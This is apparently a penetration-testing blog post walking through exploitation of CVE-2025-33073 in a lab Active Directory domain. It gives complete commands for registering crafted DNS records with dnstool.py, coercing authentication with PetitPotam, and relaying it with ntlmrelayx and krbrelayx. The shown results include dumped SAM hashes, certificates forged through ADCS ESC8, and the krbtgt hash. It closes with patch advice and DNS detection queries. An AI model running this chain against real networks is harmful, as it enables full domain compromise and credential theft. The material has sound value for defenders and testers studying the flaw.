---
title: "Sysadmins in Shambles (CVE-2025-33073)"
description: "Exploitation scenarios for CVE-2025-33073: reflecting NTLM and Kerberos authentication, and relaying to ADCS."
authors: [zavier]
---

# Sysadmins in Shambles (CVE-2025-33073)

Recently, a post by [synacktiv](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025) demonstrated the capabilities of [CVE-2025-33073](https://nvd.nist.gov/vuln/detail/CVE-2025-33073) which allows for an authenticated domain user to escalate to `NT AUTHORITY\SYSTEM` on any machine, given the following conditions:

* The target machine must `not` have SMB Signing enabled.
* The attacker `must` be able to create DNS records in the domain

Both of which are default configurations in many Active Directory environments, with the exception of Domain Controllers which typically have SMB signing enabled by default.

This post aims to highlight possible exploitation scenarios of this vulnerability, but will not go into detail about the vulnerability itself. For more information, please refer to the [synacktiv post](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025).

<div class="toc-container">
    <button class="toc-toggle" onclick="toggleToc()">Table of Contents</button>
    <div class="toc-content" id="tocContent">
        <ol>
            <li>
                <a href="#context">Context</a>
            </li>
            <li>
                <a href="#reflecting-ntlm-to-self">Reflecting NTLM to Self</a>
                <ul>
                    <li><a href="#registering-dns">Registering DNS</a></li>
                    <li><a href="#performing-the-relay">Performing the Relay</a></li>
                </ul>
            </li>
            <li>
                <a href="#reflecting-kerberos">Reflecting Kerberos?</a>
            </li>
            <li>
                <a href="#reflecting-to-http-adcs">Reflecting to HTTP (ADCS)</a>
                <ul>
                    <li><a href="#reflecting-to-certificate-authority-self-relay">Reflecting to Certificate Authority (Self-Relay)</a></li>
                    <li><a href="#relaying-to-domain-machines">Relaying to Domain Machines</a></li>
                </ul>
            </li>
            <li>
                <a href="#summary--patches">Summary & Patches</a>
                <ul>
                    <li><a href="#detection-guidelines">Detection Guidelines</a></li>
                </ul>
            </li>
        </ol>
    </div>
</div>
## Context

The `PALACE-DC.jess.kingdom` domain controller has SMB signing enabled, and serves as the DNS server for the domain. The `SCRIPTORIUM.jess.kingdom` machine is a domain-joined machine that does not have SMB signing enabled. The attacker has the ability to create DNS records in the domain.

Furthermore, the DC has Active Directory Certificate Services (ADCS) installed and is vulnerable to `ESC8`.

![nxc smb output showing SMB signing disabled on SCRIPTORIUM and enabled on PALACE-DC](../assets/img/sysadmin/a4d122baa97922b1b76a927ba6ad855b.png)

The attacker's IP address is: `198.51.100.5`.

## Reflecting NTLM to Self

> NTLM Reflection can be thought of as an NTLM relay to self, which should not be possible.

[CVE-2025-33073](https://nvd.nist.gov/vuln/detail/CVE-2025-33073) makes use of a maliciously crafted DNS record to coerce `LSASS.exe` (running as `SYSTEM`) into authenticating to an attacker-controlled server with a `SYSTEM` token. An example of such a hostname is `localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA` which will cause the server to perform "local" NTLM authentication to `localhost`.

The above DNS record can be used "as-is" for all domain-joined machines because `localhost` always triggers the localhost detection logic, this relieves the attacker of having to create a DNS record for each machine they want to exploit. The attacker can simply create a DNS record with the hostname `localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA` and point it to their own IP address.

The downside to this approach is that `Kerberos` authentication will not be possible, as the `Negotiate` package will choose `NTLM` over `Kerberos`. For the following attack, we will be targeting the `SCRIPTORIUM.jess.kingdom` machine.

### Registering DNS

To register the DNS record, we can use [dnstool.py](https://github.com/dirkjanm/krbrelayx/blob/master/dnstool.py):

```bash
/opt/tools/krbrelayx/dnstool.py -u 'jess.kingdom\Doros_ARCHIVON' -p 'bO3n21E6rc' 10.3.20.31 -a 'add' -r 'localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA' -d '198.51.100.5'
```

![dnstool.py successfully adding the malicious localhost DNS record pointing to 198.51.100.5](../assets/img/sysadmin/4bc6c836aad19d1fc0d0f88818028ae6.png)

Alternatively, we may register the DNS record for the particular machine:

```bash
/opt/tools/krbrelayx/dnstool.py -u 'jess.kingdom\Doros_ARCHIVON' -p 'bO3n21E6rc' 10.3.20.31 -a 'add' -r 'scriptorium1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA' -d '198.51.100.5'
```

![dnstool.py successfully adding the malicious scriptorium DNS record pointing to 198.51.100.5](../assets/img/sysadmin/45eb12f51268946ed8d81899b105d65d.png)

After waiting for the DNS record to propagate, we can verify that the DNS record has been created:

```
┌──(kali㉿kali)-[~/oops]
└─$ dig localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA.jess.kingdom @PALACE-DC.jess.kingdom
...
localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA.jess.kingdom. 180 IN A 198.51.100.5
...

┌──(kali㉿kali)-[~/oops]
└─$ dig SCRIPTORIUM1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA.jess.kingdom @PALACE-DC.jess.kingdom
...
SCRIPTORIUM1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA.jess.kingdom. 180 IN A 198.51.100.5
...
```

### Performing the Relay

In a typical NTLM relay scenario, you could always coerce SMB authentication from a target machine using a tool such as [PetitPotam](https://github.com/topotam/PetitPotam). However, there are 2 problems: self-relay is not possible, and the relayed authentication will be from the machine account (`SCRIPTORIUM$`), which does not have local administrator privileges to themselves.

Attempting to perform the relay traditionally will result in an authentication failure, as the target machine will attempt to authenticate to itself, which is not possible:

![PetitPotam coercing SCRIPTORIUM to authenticate to the attacker IP 198.51.100.5 and reporting Attack worked!](../assets/img/sysadmin/73bb8be82cadc18208525c84f0a9234f.png)

![ntlmrelayx failing to authenticate as SCRIPTORIUM$ when relaying SCRIPTORIUM back to itself over SMB](../assets/img/sysadmin/5cb10b642304f7dc98b5d73b20d7018e.png)

However, coercing authentication to the maliciously crafted DNS name will "trick" the target machine into thinking that it's authenticating to itself locally. Furthermore, a `SYSTEM` token will be used to authenticate, which will allow us to perform a SAM dump.

```
/opt/tools/PetitPotam/PetitPotam.py -d 'jess.kingdom' -u 'Doros_ARCHIVON' -p 'bO3n21E6rc' localhost1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA SCRIPTORIUM.jess.kingdom
```

![PetitPotam coercing SCRIPTORIUM to authenticate to the malicious localhost DNS name and reporting Attack worked!](../assets/img/sysadmin/996bb389b60b87f2d8c7ea59625199b4.png)

```
ntlmrelayx.py -t "smb://SCRIPTORIUM.jess.kingdom" -smb2support
```

![ntlmrelayx successfully relaying SCRIPTORIUM to itself over SMB and dumping its local SAM hashes](../assets/img/sysadmin/e2f4bbf744f90409282c62cb47eaee7f.png)

## Reflecting Kerberos?

In the case that NTLM authentication is disabled on the forest, we can still use this primitive to relay authentication to the target machine using Kerberos. This can be done using [krbrelayx.py](https://github.com/dirkjanm/krbrelayx/blob/master/krbrelayx.py) with slight modifications that can be found in the original blog post by [synacktiv](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025).

Attempting to relay Kerberos authentication using the `localhost` DNS record will not work as mentioned earlier.

![PetitPotam coercing SCRIPTORIUM with the malicious localhost DNS name for the Kerberos relay attempt](../assets/img/sysadmin/dc582dc300d2d9654831f19cedef4211.png)

![krbrelayx receiving a connection from SCRIPTORIUM at 10.3.20.21 but making no further progress](../assets/img/sysadmin/54fb610dacfd1ccb4383fb0433c01401.png)

Instead, we need to use the malicious DNS record that we created for the specific machine (`SCRIPTORIUM1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA`):

```
/opt/tools/PetitPotam/PetitPotam.py -d 'jess.kingdom' -u 'Doros_ARCHIVON' -p 'bO3n21E6rc' SCRIPTORIUM1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA SCRIPTORIUM.jess.kingdom
```

![PetitPotam coercing SCRIPTORIUM to authenticate to the malicious SCRIPTORIUM DNS name and reporting Attack worked!](../assets/img/sysadmin/9bde1d96aa87571714d805c247cc5a0f.png)

```
/opt/tools/krbrelayx/krbrelayx.py -t 'SCRIPTORIUM.jess.kingdom' -smb2support
```

![krbrelayx relaying Kerberos authentication from SCRIPTORIUM back to itself and dumping its local SAM hashes](../assets/img/sysadmin/51c4c28a026c5ee942446981394f79bc.png)

## Reflecting to HTTP (ADCS)

> This primitive is not unique to CVE-2025-33073, and is possible as long as Kerberos authentication coercion can be made. See: [here](https://www.thehacker.recipes/ad/movement/kerberos/relay#abuse-from-dns-poisoning)

If we attempt the same relay to the domain controller, we will not be able to perform the relay as the domain controller has SMB signing enabled. The following DNS record was also added:

```
/opt/tools/krbrelayx/dnstool.py -u 'jess.kingdom\Doros_ARCHIVON' -p 'bO3n21E6rc' 10.3.20.31 -a 'add' -r 'palace-dc1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA' -d '198.51.100.5'
```

![krbrelayx relay to SMB on PALACE-DC failing because the target server enforces signing](../assets/img/sysadmin/Yet05Qi.png)

Traditionally, it's not been possible to abuse ESC8 to compromise the Certificate Authority (CA) as the HTTP enrollment endpoint is on the CA - and that would be a violation of the "no self-relay" rule. 

However, as mentioned briefly in [the previous blog post](https://blog.async.sg/sincon-2025-adcs-relay.html) - you can still relay to ESC8 using Kerberos. In addition to that, relaying with Kerberos breaks the "no self-relay" rule, as it does not contain a MIC. This allows us to compromise the `CA`, and the entire forest shortly after.

### Reflecting to Certificate Authority (Self-Relay)

Using the same technique as before, we can coerce Kerberos authentication to the domain controller using the malicious DNS record:

```
/opt/tools/PetitPotam/PetitPotam.py -d 'jess.kingdom' -u 'Doros_ARCHIVON' -p 'bO3n21E6rc' palace-dc1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA palace-dc.jess.kingdom
```

![PetitPotam coercing PALACE-DC to authenticate to the malicious palace-dc DNS name and reporting Attack worked!](../assets/img/sysadmin/1.jpg)

Now, we can relay the Kerberos authentication to the domain controller's HTTP enrollment endpoint using `krbrelayx.py`:

```
/opt/tools/krbrelayx/krbrelayx.py --target 'http://PALACE-DC.jess.kingdom/certsrv/certfnsh.asp' --adcs --template 'DomainController' --victim 'PALACE-DC$'
```

![krbrelayx relaying PALACE-DC to its own HTTP enrollment endpoint and saving a certificate as PALACE-DC$.pfx](../assets/img/sysadmin/2.jpg)

Using the generated certificate, we can very simply compromise the forest (as the `CA` is also the `DC`).

![nxc smb authenticating to PALACE-DC with the PALACE-DC$ certificate and dumping the krbtgt hash from NTDS](../assets/img/sysadmin/3.jpg)

### Relaying to Domain Machines

In some environments, `NTLM` authentication may be disabled. In such cases, it's a common misconception that `ESC8` is not exploitable. In addition to enabling HTTPS and enforcing EPA, [Microsoft also recommends disabling NTLM authentication](https://support.microsoft.com/en-us/topic/kb5005413-mitigating-ntlm-relay-attacks-on-active-directory-certificate-services-ad-cs-3612b773-4043-4aa9-b23d-b87910cd3429). Unfortunately, it is still possible to relay Kerberos authentication to domain machines using the same technique as before.

As the target endpoint is the `CA` (`palace-dc`), the DNS string must be: `palace-dc1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA` so that the associated SPN in the relayed ticket is `cifs/palace-dc`.

```
/opt/tools/PetitPotam/PetitPotam.py -d 'jess.kingdom' -u 'Doros_ARCHIVON' -p 'bO3n21E6rc' palace-dc1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA SCRIPTORIUM.jess.kingdom
```

![PetitPotam coercing SCRIPTORIUM to authenticate to the malicious palace-dc DNS name and reporting Attack worked!](../assets/img/sysadmin/20d83fa61526390953f13652cbaec77c.png)

The `--victim` flag is used to specify the account name used in the certificate, as the `ntlmrelayx.py` library may fail to determine the correct account name to use in the certificate. In this case, we will use `SCRIPTORIUM$` as the victim account.

```
/opt/tools/krbrelayx/krbrelayx.py --target 'https://PALACE-DC.jess.kingdom/certsrv/certfnsh.asp' --adcs --template 'Machine' --victim 'SCRIPTORIUM$'
```

![krbrelayx relaying SCRIPTORIUM to the PALACE-DC HTTPS enrollment endpoint and saving SCRIPTORIUM$.pfx](../assets/img/sysadmin/10796a351068cd7270c7d4427588f118.png)

And similarly, this certificate can be used to compromise the `SCRIPTORIUM` machine using [S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13):

![nxc smb using the SCRIPTORIUM$ certificate to impersonate Administrator through S4U and dump SAM hashes](../assets/img/sysadmin/e99c74a91d192594f258c71bb09431c8.png)

## Summary & Patches

Details can be found at these links:
* [https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
* [https://www.tenable.com/blog/microsofts-june-2025-patch-tuesday-addresses-65-cves-cve-2025-33053](https://www.tenable.com/blog/microsofts-june-2025-patch-tuesday-addresses-65-cves-cve-2025-33053)
* [https://googleprojectzero.blogspot.com/2021/10/using-kerberos-for-authentication-relay.html](https://googleprojectzero.blogspot.com/2021/10/using-kerberos-for-authentication-relay.html)
* [https://nvd.nist.gov/vuln/detail/CVE-2025-33073](https://nvd.nist.gov/vuln/detail/CVE-2025-33073)

In order to mitigate this vulnerability, it is recommended to install the [latest security updates](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073) and enable SMB signing on all machines in the domain.

### Detection Guidelines

Thankfully this vulnerability, as well as the trick to coerce `Kerberos` authentication requires an attacker to create a relatively strange DNS record (ending with `1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA`). It is possible to hunt for the creation of such DNS records using the following PowerShell command:

```powershell
Get-DnsServerResourceRecord -ZoneName "jess.kingdom" | Where-Object { $_.HostName -like "*1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA*" }

HostName                  RecordType Type       Timestamp            TimeToLive      RecordData
--------                  ---------- ----       ---------            ----------      ----------
localhost1UWhRCAAAAAAA... A          1          0                    00:03:00        198.51.100.5
PALACE-DC1UWhRCAAAAAAA... A          1          0                    00:03:00        198.51.100.5
SCRIPTORIUM1UWhRCAAAAA... A          1          0                    00:03:00        198.51.100.5
```

Alternatively, you may opt to create alerts for DNS queries against any hostname with `1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA`. This is a good indicator that an attacker is attempting to exploit this vulnerability.

```
(dns.question.type : "A" and dns.question.name : *1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA*)
```

![Elastic log entries showing DNS A queries for the malicious SCRIPTORIUM and palace-dc hostnames, highlighted in yellow](../assets/img/sysadmin/90c7ce91334c42784c0f8f5918467df2.png)